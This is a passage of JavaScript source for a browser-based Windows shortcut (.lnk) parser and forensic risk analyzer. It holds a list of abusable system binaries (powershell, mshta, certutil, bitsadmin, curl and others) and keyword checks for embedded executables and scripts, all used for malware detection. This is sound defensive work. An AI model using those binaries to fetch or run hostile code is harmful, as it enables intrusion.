// LnkAssistant Web — Zero-dependency client-side MS-SHLLINK (.lnk) & .url
// parser, generator, forensic decoder, static risk analyzer, diff engine,
// and optional WebAssembly accelerator.

export const LNK_SIGNATURE = new Uint8Array([
  0x4c, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00,
  0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
]);

export const LEGACY_ENCODINGS = [
  { label: 'Western (windows-1252)', encoding: 'windows-1252', codePage: 1252 },
  { label: 'Simplified Chinese (gbk)', encoding: 'gbk', codePage: 936 },
  { label: 'Traditional Chinese (big5)', encoding: 'big5', codePage: 950 },
  { label: 'Japanese (shift-jis)', encoding: 'shift-jis', codePage: 932 },
  { label: 'Korean (euc-kr)', encoding: 'euc-kr', codePage: 949 },
  { label: 'Cyrillic (windows-1251)', encoding: 'windows-1251', codePage: 1251 },
  { label: 'UTF-8 (utf-8)', encoding: 'utf-8', codePage: 65001 },
  { label: 'Latin-1 (iso-8859-1)', encoding: 'iso-8859-1', codePage: 28591 },
];

const CODEPAGE_TO_ENCODING = {
  1252: 'windows-1252',
  936: 'gbk',
  950: 'big5',
  932: 'shift-jis',
  949: 'euc-kr',
  1251: 'windows-1251',
  65001: 'utf-8',
  28591: 'iso-8859-1',
};

const ENCODING_TO_CODEPAGE = {
  'windows-1252': 1252,
  gbk: 936,
  gb18030: 936,
  big5: 950,
  'shift-jis': 932,
  shift_jis: 932,
  'euc-kr': 949,
  'windows-1251': 1251,
  'utf-8': 65001,
  utf8: 65001,
  'iso-8859-1': 28591,
  'latin1': 28591,
};

const KNOWN_FOLDERS = new Map([
  ['20d04fe0-3aea-1069-a2d8-08002b30309d', 'My Computer'],
  ['450d8fba-ad25-11d0-98a8-0800361b1103', 'My Documents'],
  ['645ff040-5081-101b-9f08-00aa002f954e', 'Recycle Bin'],
  ['ff393560-c2a7-11cf-bff4-444553540000', 'History'],
  ['208d2c60-3aea-1069-a2d7-08002b30309d', 'Network'],
  ['d20ea4e1-3957-11d2-a40b-0c5020524153', 'Administrative Tools'],
  ['7bd29e00-76c1-11cf-9dd0-00a0c9034933', 'Fonts'],
  ['fd228cb7-ae11-4ae3-864c-16f3910ab8fe', 'Libraries'],
  ['b4bfcc3a-db2c-424c-b029-7fe99a87c641', 'Desktop'],
  ['f02c1a0d-be21-4350-88b0-7367fc96ef3c', 'Network Connections'],
  ['374de290-123f-4565-9164-39c4925e467b', 'Downloads'],
  ['b7bede81-df94-4682-a7d8-57a52620b86f', 'Programs and Features'],
  ['d34df89c-7d98-4355-9ad1-5eb0927e5c4a', 'Public'],
  ['1f4de370-d627-11d1-ba4f-00a0c91eedba', 'Pictures'],
  ['fdd39ad0-238f-46af-adb4-6c85480369c7', 'Documents'],
  ['3d1d4be3-4556-4f02-935a-24a9c1104a48', 'Music'],
  ['7d1d3a04-debb-4115-95cf-2f29da2920da', 'Videos'],
  ['0762d272-c50a-4bb0-a382-697dcd729b80', 'Control Panel'],
  ['724ef170-a42d-4fef-9f26-b60e846fba4f', 'Start Menu'],
  ['4c5c32ff-bfc0-4b15-8523-4a64f5a117f8', 'Quick Access'],
  ['b97d20bb-f46a-4c97-ba10-5e3608430854', 'Device Manager'],
  ['8e74d236-7f35-4720-b138-1fed0b85ea75', 'Sync Center'],
  ['0ac0837c-bbf8-452a-850d-79d08e667ca7', 'This PC'],
  ['31c0dd25-9439-4f12-bf41-7ff4eda38722', 'Recent Items'],
  ['5fa96407-7e77-483c-ac93-691d05850de8', 'Bluetooth Devices'],
  ['21ec2020-3aea-1069-a2dd-08002b30309d', 'Control Panel'],
  ['59031a47-3f72-44a7-89c5-5595fe6b30ee', 'Users'],
  ['93412589-74d4-4e4e-ad0e-e0cb621440fd', 'OneDrive'],
  ['98ec0e18-2098-4d44-8644-66979315a281', 'Saved Pictures'],
  ['b7534046-3ec3-4d57-a5df-3bd9c70b8c09', 'Applications'],
  ['1cf1260c-4dd0-4ebb-811f-33c57269944c', 'Music'],
  ['ae50c081-ebd2-438a-8655-8a092e34987a', 'Videos'],
  ['f86fa3ab-70d2-4fc7-9c99-fcbf05467f3a', 'Public Videos'],
  ['6d809377-6af0-444b-8957-a3773f02200e', 'Program Files'],
  ['7c5a40ef-a0fb-4bfc-874a-c0f2e0b9fa8e', 'Program Files (x86)'],
  ['f38bf404-1d43-42f2-9305-67de0b28fc23', 'Windows'],
  ['1ac14e77-02e7-4e5d-b744-2eb1ae5198b7', 'System32'],
  ['8983036c-27c0-404b-8f08-102d10dcfd74', 'Roaming'],
  ['4badfc52-5034-46e4-a2ba-21cc987be871', 'Startup'],
  ['df7266ac-9274-4867-8d55-3bd661de872d', 'Games'],
  ['de61d971-5ebc-4f02-a3a9-6c82895e5c04', 'Storage Devices'],
  ['1777f761-68ad-4d8a-87bd-30b759fa33dd', 'Favorites'],
  ['bfb9d5e0-c6a9-404c-b2b2-ae6db6af4968', 'Programs'],
  ['dfdf76a2-c82a-4d63-906a-5644ac457385', 'Public Documents'],
  ['de92c1c7-837f-4f69-a3bb-86e631204a23', 'Recorded TV'],
  ['18989b1d-99b5-455b-841c-ab7c74e4ddfc', 'Saved Games'],
  ['0db7e03f-fc29-4dc6-9020-ff41b59e513a', 'Recorded TV'],
  ['b2c5e279-7add-439f-b28c-c41fe1bbf672', 'Camera Roll'],
]);

const CSIDL_NAMES = new Map([
  [0x00, 'CSIDL_DESKTOP'],
  [0x02, 'CSIDL_PROGRAMS'],
  [0x05, 'CSIDL_PERSONAL'],
  [0x06, 'CSIDL_FAVORITES'],
  [0x07, 'CSIDL_STARTUP'],
  [0x08, 'CSIDL_RECENT'],
  [0x09, 'CSIDL_SENDTO'],
  [0x0b, 'CSIDL_STARTMENU'],
  [0x10, 'CSIDL_DESKTOPDIRECTORY'],
  [0x11, 'CSIDL_DRIVES'],
  [0x14, 'CSIDL_FONTS'],
  [0x16, 'CSIDL_COMMON_STARTMENU'],
  [0x17, 'CSIDL_COMMON_PROGRAMS'],
  [0x18, 'CSIDL_COMMON_STARTUP'],
  [0x19, 'CSIDL_COMMON_DESKTOPDIRECTORY'],
  [0x1a, 'CSIDL_APPDATA'],
  [0x1c, 'CSIDL_LOCAL_APPDATA'],
  [0x23, 'CSIDL_COMMON_APPDATA'],
  [0x24, 'CSIDL_WINDOWS'],
  [0x25, 'CSIDL_SYSTEM'],
  [0x26, 'CSIDL_PROGRAM_FILES'],
  [0x27, 'CSIDL_MYPICTURES'],
  [0x28, 'CSIDL_PROFILE'],
  [0x29, 'CSIDL_SYSTEMX86'],
  [0x2a, 'CSIDL_PROGRAM_FILESX86'],
  [0x2b, 'CSIDL_PROGRAM_FILES_COMMON'],
  [0x2e, 'CSIDL_COMMON_DOCUMENTS'],
]);

const NETWORK_PROVIDERS = new Map([
  [0x00020000, 'WNNC_NET_LANMAN (SMB/CIFS)'],
  [0x00030000, 'WNNC_NET_NETWARE'],
  [0x00040000, 'WNNC_NET_VINES'],
  [0x001a0000, 'WNNC_NET_AVID'],
  [0x002e0000, 'WNNC_NET_DAV (WebDAV)'],
  [0x002f0000, 'WNNC_NET_RDR2SAMPLE'],
  [0x003b0000, 'WNNC_NET_9P (WSL)'],
]);

const LINK_FLAG_NAMES = [
  'IDList', 'LinkInfo', 'Name', 'RelativePath', 'WorkingDir', 'Arguments',
  'IconLocation', 'Unicode', 'ForceNoLinkInfo', 'ExpString', 'SeparateProcess',
  'Reserved', 'DarwinID', 'RunAsUser', 'ExpIcon', 'NoPidlAlias', 'Reserved',
  'ShimLayer', 'ForceNoLinkTrack', 'TargetMetadata', 'DisableLinkPathTracking',
  'DisableKnownFolderTracking', 'DisableKnownFolderAlias', 'AllowLinkToLink',
  'UnaliasOnSave', 'PreferEnvironmentPath', 'KeepLocalIDListForUNC',
];

const FILE_ATTR_NAMES = [
  'ReadOnly', 'Hidden', 'System', 'Reserved', 'Directory', 'Archive', 'Device',
  'Normal', 'Temporary', 'Sparse', 'ReparsePoint', 'Compressed', 'Offline',
  'NotContentIndexed', 'Encrypted',
];

const DRIVE_TYPES = [
  'Unknown', 'No root directory', 'Removable', 'Fixed',
  'Remote', 'CD-ROM', 'RAM disk',
];

const LOLBINS = new Set([
  'powershell.exe', 'pwsh.exe', 'cmd.exe', 'mshta.exe', 'wscript.exe',
  'cscript.exe', 'rundll32.exe', 'regsvr32.exe', 'certutil.exe',
  'bitsadmin.exe', 'msiexec.exe', 'wmic.exe', 'forfiles.exe', 'pcalua.exe',
  'installutil.exe', 'regasm.exe', 'regsvcs.exe', 'msxsl.exe', 'hh.exe',
  'conhost.exe', 'cmstp.exe', 'odbcconf.exe', 'mavinject.exe',
  'scriptrunner.exe', 'bash.exe', 'wsl.exe', 'curl.exe', 'ftp.exe',
  'schtasks.exe', 'sc.exe', 'vssadmin.exe', 'wbadmin.exe', '%comspec%',
]);

export const RISK_LEVEL_NAMES = ['Clean', 'Low', 'Medium', 'High', 'Critical'];

// --- Optional WebAssembly Acceleration Hook ---
let wasmModule = null;
let wasmInitAttempted = false;

export async function initWasm(wasmUrl = './lnk_wasm.js') {
  wasmInitAttempted = true;
  try {
    const mod = await import(/* @vite-ignore */ wasmUrl);
    const factory = mod.default || mod.createLnkWasm;
    if (typeof factory === 'function') {
      wasmModule = await factory();
      return { available: true, engine: 'wasm' };
    }
  } catch {
    wasmModule = null;
  }
  return { available: false, engine: 'js' };
}

export function getEngineInfo() {
  return {
    engine: wasmModule ? 'wasm' : 'js',
    wasmReady: Boolean(wasmModule),
    wasmAttempted: wasmInitAttempted,
  };
}

// --- Pure JS Synchronous SHA-256 ---
const SHA256_K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
  0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
  0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
  0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
  0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
  0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
  0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
  0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
  0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
  0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
  0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);

export function sha256Hex(input) {
  const data = toUint8Array(input);
  const len = data.length;
  const bitLenHi = Math.floor((len * 8) / 0x100000000);
  const bitLenLo = (len * 8) >>> 0;

  let h0 = 0x6a09e667, h1 = 0xbb67ae85, h2 = 0x3c6ef372, h3 = 0xa54ff53a;
  let h4 = 0x510e527f, h5 = 0x9b05688c, h6 = 0x1f83d9ab, h7 = 0x5be0cd19;
  const w = new Uint32Array(64);

  function compress(buf, off) {
    for (let i = 0; i < 16; i++) {
      const p = off + i * 4;
      w[i] = ((buf[p] << 24) | (buf[p + 1] << 16) | (buf[p + 2] << 8) | buf[p + 3]) >>> 0;
    }
    for (let i = 16; i < 64; i++) {
      const a = w[i - 15];
      const s0 = ((a >>> 7) | (a << 25)) ^ ((a >>> 18) | (a << 14)) ^ (a >>> 3);
      const b = w[i - 2];
      const s1 = ((b >>> 17) | (b << 15)) ^ ((b >>> 19) | (b << 13)) ^ (b >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }
    let a = h0, b = h1, c = h2, d = h3, e = h4, f = h5, g = h6, h = h7;
    for (let i = 0; i < 64; i++) {
      const S1 = ((e >>> 6) | (e << 26)) ^ ((e >>> 11) | (e << 21)) ^ ((e >>> 25) | (e << 7));
      const ch = (e & f) ^ ((~e) & g);
      const t1 = (h + S1 + ch + SHA256_K[i] + w[i]) >>> 0;
      const S0 = ((a >>> 2) | (a << 30)) ^ ((a >>> 13) | (a << 19)) ^ ((a >>> 22) | (a << 10));
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const t2 = (S0 + maj) >>> 0;
      h = g; g = f; f = e; e = (d + t1) >>> 0;
      d = c; c = b; b = a; a = (t1 + t2) >>> 0;
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0;
    h4 = (h4 + e) >>> 0; h5 = (h5 + f) >>> 0; h6 = (h6 + g) >>> 0; h7 = (h7 + h) >>> 0;
  }

  const fullBytes = len & ~63;
  for (let off = 0; off < fullBytes; off += 64) compress(data, off);

  const rem = len - fullBytes;
  const padBlocks = rem + 9 <= 64 ? 1 : 2;
  const tail = new Uint8Array(padBlocks * 64);
  tail.set(data.subarray(fullBytes), 0);
  tail[rem] = 0x80;
  const dv = new DataView(tail.buffer);
  dv.setUint32(tail.length - 8, bitLenHi, false);
  dv.setUint32(tail.length - 4, bitLenLo, false);
  for (let off = 0; off < tail.length; off += 64) compress(tail, off);

  return [h0, h1, h2, h3, h4, h5, h6, h7]
    .map((v) => v.toString(16).padStart(8, '0'))
    .join('');
}

// --- Low-level Binary & Forensic Helpers ---
export function toUint8Array(input) {
  if (input instanceof Uint8Array) return input;
  if (input instanceof ArrayBuffer) return new Uint8Array(input);
  if (ArrayBuffer.isView(input)) {
    return new Uint8Array(input.buffer, input.byteOffset, input.byteLength);
  }
  throw new TypeError('Expected Uint8Array or ArrayBuffer.');
}

function requireOk(cond, message = 'Truncated or invalid shortcut structure.') {
  if (!cond) throw new Error(message);
}

function hex32(n) {
  return '0x' + (n >>> 0).toString(16).padStart(8, '0');
}

function hex16(n) {
  return '0x' + (n & 0xffff).toString(16).padStart(4, '0');
}

function joinPath(a, b) {
  if (!a) return b || '';
  if (!b) return a;
  let left = a;
  if (left.endsWith('\\') && b.startsWith('\\')) left = left.slice(0, -1);
  else if (!left.endsWith('\\') && !b.startsWith('\\')) left += '\\';
  return left + b;
}

export function normalizeEncoding(encOrCodePage) {
  if (typeof encOrCodePage === 'number') {
    return CODEPAGE_TO_ENCODING[encOrCodePage] || 'windows-1252';
  }
  const s = String(encOrCodePage || 'windows-1252').trim().toLowerCase();
  const num = Number(s);
  if (!Number.isNaN(num) && CODEPAGE_TO_ENCODING[num]) {
    return CODEPAGE_TO_ENCODING[num];
  }
  return s || 'windows-1252';
}

function decodeBytesWithEncoding(bytes, encoding) {
  if (!bytes || bytes.length === 0) return '';
  try {
    return new TextDecoder(encoding, { fatal: false }).decode(bytes);
  } catch {
    return new TextDecoder('utf-8', { fatal: false }).decode(bytes);
  }
}

function decodeUtf16Le(bytes) {
  if (!bytes || bytes.length === 0) return '';
  const evenLen = bytes.length & ~1;
  return new TextDecoder('utf-16le').decode(bytes.subarray(0, evenLen));
}

export function filetimeToIsoUtc(ftBigInt) {
  if (!ftBigInt || ftBigInt === 0n) return 'Unknown';
  const unixMsBig = ftBigInt / 10000n - 11644473600000n;
  const unixMs = Number(unixMsBig);
  if (!Number.isFinite(unixMs) || Math.abs(unixMs) > 8.64e15) return 'Unknown';
  return new Date(unixMs).toISOString();
}

export function decodeDosDateTime(dosDate, dosTime) {
  if (!dosDate && !dosTime) return '';
  const year = ((dosDate >> 9) & 0x7f) + 1980;
  const month = (dosDate >> 5) & 0x0f;
  const day = dosDate & 0x1f;
  const hour = (dosTime >> 11) & 0x1f;
  const minute = (dosTime >> 5) & 0x3f;
  const second = (dosTime & 0x1f) * 2;
  if (month < 1 || month > 12 || day < 1 || day > 31 || hour > 23 || minute > 59 || second > 59) {
    return '';
  }
  const p2 = (v) => String(v).padStart(2, '0');
  return `${String(year).padStart(4, '0')}-${p2(month)}-${p2(day)}T${p2(hour)}:${p2(minute)}:${p2(second)}`;
}

export function formatMftReference(rawBigInt) {
  if (!rawBigInt || rawBigInt === 0n) return '';
  const entry = rawBigInt & 0xffffffffffffn;
  const seq = (rawBigInt >> 48n) & 0xffffn;
  return `Entry #${entry.toString()} (seq ${seq.toString()})`;
}

export function decodeGuid(bytes, offset = 0) {
  const dv = new DataView(bytes.buffer, bytes.byteOffset + offset, 16);
  const d1 = dv.getUint32(0, true);
  const d2 = dv.getUint16(4, true);
  const d3 = dv.getUint16(6, true);
  const d4 = bytes.subarray(offset + 8, offset + 16);
  const hx = (v, n) => v.toString(16).padStart(n, '0');
  const bare =
    `${hx(d1, 8)}-${hx(d2, 4)}-${hx(d3, 4)}-` +
    `${hx(d4[0], 2)}${hx(d4[1], 2)}-` +
    `${hx(d4[2], 2)}${hx(d4[3], 2)}${hx(d4[4], 2)}${hx(d4[5], 2)}${hx(d4[6], 2)}${hx(d4[7], 2)}`;
  return { d1, d2, d3, d4, bare, formatted: `{${bare}}` };
}

export function decodeUuidV1(guidObj) {
  const version = (guidObj.d3 >> 12) & 0x0f;
  const isRfc4122 = (guidObj.d4[0] & 0xc0) === 0x80;
  if (version !== 1 || !isRfc4122) {
    return { isV1: false, macAddress: '', multicastOrLocal: false, timestampUtc: '', clockSequence: -1 };
  }
  const clockSequence = ((guidObj.d4[0] & 0x3f) << 8) | guidObj.d4[1];
  const macBytes = guidObj.d4.subarray(2, 8);
  const macAddress = Array.from(macBytes, (b) => b.toString(16).padStart(2, '0')).join(':');
  const multicastOrLocal = (macBytes[0] & 0x01) !== 0 || (macBytes[0] & 0x02) !== 0;

  const ts100ns =
    (BigInt(guidObj.d3 & 0x0fff) << 48n) |
    (BigInt(guidObj.d2) << 32n) |
    BigInt(guidObj.d1 >>> 0);
  const unixMs = Number(ts100ns / 10000n - 12219292800000n);
  const timestampUtc =
    Number.isFinite(unixMs) && Math.abs(unixMs) <= 8.64e15
      ? new Date(unixMs).toISOString()
      : 'Unknown';

  return { isV1: true, macAddress, multicastOrLocal, timestampUtc, clockSequence };
}

export function detectOverlayMagic(bytes) {
  const n = bytes.length;
  if (n === 0) return '';
  if (n >= 2 && bytes[0] === 0x4d && bytes[1] === 0x5a) return 'PE Executable (MZ)';
  if (n >= 4 && bytes[0] === 0x50 && bytes[1] === 0x4b && bytes[2] === 0x03 && bytes[3] === 0x04) {
    return 'ZIP / Office Archive (PK)';
  }
  if (n >= 6 && bytes[0] === 0x37 && bytes[1] === 0x7a && bytes[2] === 0xbc && bytes[3] === 0xaf && bytes[4] === 0x27 && bytes[5] === 0x1c) {
    return '7-Zip Archive';
  }
  if (n >= 4 && bytes[0] === 0x52 && bytes[1] === 0x61 && bytes[2] === 0x72 && bytes[3] === 0x21) {
    return 'RAR Archive';
  }
  if (n >= 4 && bytes[0] === 0x25 && bytes[1] === 0x50 && bytes[2] === 0x44 && bytes[3] === 0x46) {
    return 'PDF Document';
  }
  if (n >= 4 && bytes[0] === 0x4d && bytes[1] === 0x53 && bytes[2] === 0x43 && bytes[3] === 0x46) {
    return 'Microsoft Cabinet (CAB)';
  }
  if (n >= 8 && bytes[0] === 0xd0 && bytes[1] === 0xcf && bytes[2] === 0x11 && bytes[3] === 0xe0) {
    return 'OLE2 / MSI Compound Binary';
  }
  if (n >= 20 && LNK_SIGNATURE.every((b, i) => bytes[i] === b)) {
    return 'Nested Shell Link (LNK)';
  }
  if (n >= 4 && bytes[0] === 0x7f && bytes[1] === 0x45 && bytes[2] === 0x4c && bytes[3] === 0x46) {
    return 'ELF Binary';
  }
  if (n >= 2 && bytes[0] === 0x1f && bytes[1] === 0x8b) return 'GZIP Stream';
  if (n >= 8 && bytes[0] === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4e && bytes[3] === 0x47) {
    return 'PNG Image';
  }
  const sampleLen = Math.min(n, 256);
  let printable = 0;
  for (let i = 0; i < sampleLen; i++) {
    const b = bytes[i];
    if ((b >= 0x20 && b <= 0x7e) || b === 9 || b === 10 || b === 13) printable++;
  }
  if (printable * 100 >= sampleLen * 85) {
    const head = new TextDecoder('ascii').decode(bytes.subarray(0, sampleLen)).toLowerCase();
    if (head.includes('<script') || head.includes('<hta:') || head.includes('<html')) {
      return 'HTML / HTA Script';
    }
    if (head.includes('powershell') || head.includes('invoke-') || head.includes('function ')) {
      return 'PowerShell / Script Text';
    }
    if (head.includes('@echo') || head.includes('cmd ')) return 'Batch Script Text';
    return 'ASCII / Script Text';
  }
  return 'Unknown Binary';
}

export function hasEnvVar(path) {
  return /%[A-Za-z0-9_()\- ]+%/.test(String(path || ''));
}

export function formatHotKey(code) {
  if (!code) return 'None';
  const parts = [];
  if (code & 0x200) parts.push('Ctrl');
  if (code & 0x400) parts.push('Alt');
  if (code & 0x100) parts.push('Shift');
  const key = code & 0xff;
  if ((key >= 48 && key <= 57) || (key >= 65 && key <= 90)) {
    parts.push(String.fromCharCode(key));
  } else if (key >= 112 && key <= 135) {
    parts.push(`F${key - 111}`);
  } else if (key === 144) {
    parts.push('Num Lock');
  } else if (key === 145) {
    parts.push('Scroll Lock');
  } else {
    parts.push(hex32(key));
  }
  return parts.join(' + ');
}

export function parseHotKey(text) {
  if (!text || text.trim().toLowerCase() === 'none') return 0;
  let code = 0;
  for (const raw of text.split('+')) {
    const tok = raw.trim().toUpperCase();
    if (tok === 'CTRL' || tok === 'CONTROL') code |= 0x200;
    else if (tok === 'ALT') code |= 0x400;
    else if (tok === 'SHIFT') code |= 0x100;
    else if (/^[A-Z0-9]$/.test(tok)) code |= tok.charCodeAt(0);
    else if (/^F([1-9]|1[0-9]|2[0-4])$/.test(tok)) code |= 111 + parseInt(tok.slice(1), 10);
    else if (tok === 'NUM LOCK') code |= 144;
    else if (tok === 'SCROLL LOCK') code |= 145;
  }
  return code;
}

export function effectiveCommand(link) {
  if (!link || !link.target) return '';
  const target = link.target.includes(' ') ? `"${link.target}"` : link.target;
  return link.arguments ? `${target} ${link.arguments}` : target;
}

function formatBits(mask, names) {
  const active = [];
  for (let i = 0; i < names.length; i++) {
    if ((mask & (1 << i)) !== 0) active.push(names[i]);
  }
  return `${hex32(mask)}${active.length ? '  ' + active.join(', ') : ''}`;
}

function folderName(guidObj) {
  return KNOWN_FOLDERS.get(guidObj.bare) || guidObj.formatted;
}

function consoleColorsSummary(attrs) {
  const colors = [
    'Black', 'DarkBlue', 'DarkGreen', 'DarkCyan', 'DarkRed', 'DarkMagenta',
    'DarkYellow', 'Gray', 'DarkGray', 'Blue', 'Green', 'Cyan', 'Red',
    'Magenta', 'Yellow', 'White',
  ];
  const fg = colors[attrs & 0x0f] || 'Unknown';
  const bg = colors[(attrs >> 4) & 0x0f] || 'Unknown';
  return `${fg} on ${bg} (${hex16(attrs)})`;
}

// --- Safe Bounds-Checked Block Reader ---
class Block {
  constructor(bytes, encoding, base = 0, ansiSamples = null) {
    this.bytes = bytes;
    this.view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
    this.encoding = encoding;
    this.base = base;
    this.ansiSamples = ansiSamples;
  }

  get size() {
    return this.bytes.length;
  }

  span(pos = 0, count = -1) {
    const len = count < 0 ? this.size - pos : count;
    if (pos < 0 || len <= 0 || pos > this.size || len > this.size - pos) return null;
    return { offset: this.base + pos, length: len };
  }

  sub(pos, count) {
    requireOk(pos >= 0 && count >= 0 && pos <= this.size && count <= this.size - pos);
    return new Block(
      this.bytes.subarray(pos, pos + count),
      this.encoding,
      this.base + pos,
      this.ansiSamples
    );
  }

  u8(pos) {
    requireOk(pos >= 0 && pos + 1 <= this.size);
    return this.view.getUint8(pos);
  }

  i8(pos) {
    requireOk(pos >= 0 && pos + 1 <= this.size);
    return this.view.getInt8(pos);
  }

  u16(pos) {
    requireOk(pos >= 0 && pos + 2 <= this.size);
    return this.view.getUint16(pos, true);
  }

  i16(pos) {
    requireOk(pos >= 0 && pos + 2 <= this.size);
    return this.view.getInt16(pos, true);
  }

  u32(pos) {
    requireOk(pos >= 0 && pos + 4 <= this.size);
    return this.view.getUint32(pos, true);
  }

  i32(pos) {
    requireOk(pos >= 0 && pos + 4 <= this.size);
    return this.view.getInt32(pos, true);
  }

  u64(pos) {
    requireOk(pos >= 0 && pos + 8 <= this.size);
    return this.view.getBigUint64(pos, true);
  }

  i64(pos) {
    requireOk(pos >= 0 && pos + 8 <= this.size);
    return this.view.getBigInt64(pos, true);
  }

  guid(pos) {
    requireOk(pos >= 0 && pos + 16 <= this.size);
    return decodeGuid(this.bytes, pos);
  }

  text(wide) {
    if (wide) return decodeUtf16Le(this.bytes);
    if (this.ansiSamples && this.bytes.some((b) => b >= 0x80)) {
      this.ansiSamples.push(this.bytes.slice());
    }
    return decodeBytesWithEncoding(this.bytes, this.encoding);
  }

  terminated(pos, wide = false) {
    const step = wide ? 2 : 1;
    let end = pos;
    while (true) {
      requireOk(end - pos < 1024 * 1024, 'Excessively long shortcut string.');
      const ch = wide ? this.u16(end) : this.u8(end);
      if (ch === 0) break;
      end += step;
    }
    const slice = this.sub(pos, end - pos);
    return {
      value: slice.text(wide),
      next: end + step,
      span: this.span(pos, end - pos + step),
    };
  }

  path(field, unicodeField, minimum) {
    const uOff = unicodeField ? this.u32(unicodeField) : 0;
    const start = uOff || this.u32(field);
    requireOk(start >= minimum);
    return this.terminated(start, uOff !== 0);
  }
}

export function detectLegacyEncodings(samples) {
  if (!samples || samples.length === 0) return [];
  const combinedLen = samples.reduce((acc, s) => acc + s.length + 1, 0);
  const merged = new Uint8Array(combinedLen);
  let p = 0;
  for (const s of samples) {
    merged.set(s, p);
    p += s.length;
    merged[p++] = 0x20;
  }

  const results = [];
  for (const item of LEGACY_ENCODINGS) {
    try {
      const text = new TextDecoder(item.encoding, { fatal: false }).decode(merged).trim();
      let replacements = 0;
      let controls = 0;
      let cjkOrCyrillic = 0;
      for (const ch of text) {
        const cp = ch.codePointAt(0);
        if (cp === 0xfffd) replacements++;
        else if (cp < 0x20 && cp !== 9 && cp !== 10 && cp !== 13) controls++;
        else if (
          (cp >= 0x4e00 && cp <= 0x9fff) ||
          (cp >= 0x3040 && cp <= 0x30ff) ||
          (cp >= 0xac00 && cp <= 0xd7af) ||
          (cp >= 0x0400 && cp <= 0x04ff)
        ) {
          cjkOrCyrillic++;
        }
      }
      const score = 100 - replacements * 25 - controls * 15 + Math.min(40, cjkOrCyrillic * 4);
      results.push({
        encoding: item.encoding,
        codePage: item.codePage,
        label: item.label,
        preview: text.slice(0, 60),
        score,
      });
    } catch {
      // Encoding unavailable in runtime
    }
  }
  results.sort((a, b) => b.score - a.score);
  return results;
}

// --- MS-SHLLINK Section Readers ---
function makeSection(title, category, span = null) {
  return {
    title,
    category,
    span,
    fields: [],
    add(name, value, fieldSpan = null) {
      if (value === undefined || value === null || value === '') return;
      this.fields.push({ name, value: String(value), span: fieldSpan });
    },
  };
}

function readLinkInfo(info, section) {
  const h = info.u32(4);
  const flags = info.u32(8);
  requireOk((h === 28 || h >= 36) && h <= info.size);
  const suffixRes = info.path(24, h >= 36 ? 32 : 0, h);
  let local = '';
  let share = '';

  if (flags & 1) {
    const offset = info.u32(12);
    requireOk(offset >= h);
    const volume = info.sub(offset, info.u32(offset));
    const dt = volume.u32(4);
    section.add('Drive type', DRIVE_TYPES[dt] || 'Unknown', volume.span(4, 4));
    section.add('Serial number', hex32(volume.u32(8)), volume.span(8, 4));
    const wide = volume.u32(12) === 20;
    const volLabel = volume.path(12, wide ? 16 : 0, wide ? 20 : 16);
    section.add('Volume label', volLabel.value, volLabel.span);
    const ansiLocal = info.path(16, 0, h);
    section.add('Local base path (ANSI)', ansiLocal.value, ansiLocal.span);
    const fullLocal = info.path(16, h >= 36 ? 28 : 0, h);
    local = fullLocal.value;
    section.add('Local base path', local, fullLocal.span);
  }

  if (flags & 2) {
    const offset = info.u32(20);
    requireOk(offset >= h);
    const net = info.sub(offset, info.u32(offset));
    const wide = net.u32(8) > 20;
    const shareRes = net.path(8, wide ? 20 : 0, wide ? 28 : 20);
    share = shareRes.value;
    section.add('Network share', share, shareRes.span);
    if (net.u32(4) & 1) {
      const devRes = net.path(12, wide ? 24 : 0, wide ? 28 : 20);
      section.add('Device', devRes.value, devRes.span);
    }
    if (net.u32(4) & 2) {
      const provId = net.u32(16);
      section.add('Network provider', NETWORK_PROVIDERS.get(provId) || hex32(provId), net.span(16, 4));
    }
  }

  section.add('Common suffix', suffixRes.value, suffixRes.span);
  return joinPath(local || share, suffixRes.value);
}

function readItems(list, section) {
  requireOk(list.size <= 65535, 'Oversized target ID list.');
  let volume = '';
  let shortPath = '';
  let longPath = '';
  let localized = '';
  let pos = 0;

  while (pos + 2 <= list.size) {
    const length = list.u16(pos);
    if (length === 0) break;
    const item = list.sub(pos, length);
    pos += length;
    const type = item.u8(2);

    switch (type & 0x70) {
      case 0x10:
        if (length >= 20) {
          section.add('Root folder', folderName(item.guid(4)), item.span(4, 16));
        }
        break;
      case 0x20:
        if (type & 1) {
          const volRes = item.terminated(3, false);
          volume = volRes.value;
          section.add('Volume', volume, volRes.span);
        }
        break;
      case 0x40:
        if (length > 5) {
          const locRes = item.terminated(5, false);
          section.add('Network location', locRes.value, locRes.span);
          if (locRes.value.startsWith('\\\\')) volume = locRes.value;
        }
        break;
      case 0x30: {
        const nameRes = item.terminated(14, (type & 4) !== 0);
        const name = nameRes.value;
        let full = name;
        let display = '';

        if (length >= 12) {
          const modDos = decodeDosDateTime(item.u16(8), item.u16(10));
          if (modDos) section.add(`Item modified (${name})`, modDos, item.span(8, 4));
        }

        let p = nameRes.next + (nameRes.next % 2);
